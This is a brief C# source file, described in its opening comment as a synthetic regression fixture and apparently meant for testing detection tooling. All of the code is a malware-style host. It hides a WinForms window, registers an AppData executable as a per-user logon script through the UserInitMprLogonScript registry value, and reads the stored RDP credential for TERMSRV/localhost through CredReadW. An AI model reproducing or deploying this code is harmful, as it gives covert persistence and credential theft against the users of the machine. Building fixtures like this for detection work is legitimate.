// Synthetic regression fixture: a hidden WinForms host that registers a logon
// script under the current user and reads a stored RDP credential.
using System;
using System.Runtime.InteropServices;
using System.Windows.Forms;
using Microsoft.Win32;

static class HiddenHost
{
    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode, EntryPoint = "CredReadW")]
    static extern bool CredRead(string target, uint type, uint flags, out IntPtr cred);

    [STAThread]
    static void Main()
    {
        var form = new Form();
        form.Opacity = 0.01;
        form.ShowIcon = false;
        form.ShowInTaskbar = false;

        using (var env = Registry.CurrentUser.OpenSubKey("Environment", true))
        {
            env.SetValue("UserInitMprLogonScript", @"C:\Users\user\AppData\Roaming\example\agent.exe", RegistryValueKind.String);
        }

        IntPtr cred;
        CredRead("TERMSRV/localhost", 1, 0, out cred);
        Application.Run(form);
    }
}
